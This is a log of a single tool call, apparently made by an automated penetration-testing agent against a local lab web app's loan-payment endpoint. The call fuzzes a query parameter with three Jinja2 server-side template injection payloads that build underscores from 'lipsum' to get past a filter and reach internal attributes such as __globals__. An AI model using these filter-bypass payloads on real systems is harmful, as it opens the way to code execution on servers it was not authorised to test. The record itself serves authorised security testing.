# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":3,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%print(request|attr(lipsum|string|last~lipsum|string|last~%27name%27~lipsum|string|last~lipsum|string|last))%}","{%print(lipsum|attr(lipsum|string|last~lipsum|string|last~%27global%27~lipsum|string|last~lipsum|string|last))%}","{%print(cycler|attr(lipsum|string|last~lipsum|string|last~%27init%27~lipsum|string|last~lipsum|string|last))%}"]}},"identifier":"ssti_attr_underscore_escape"}
```

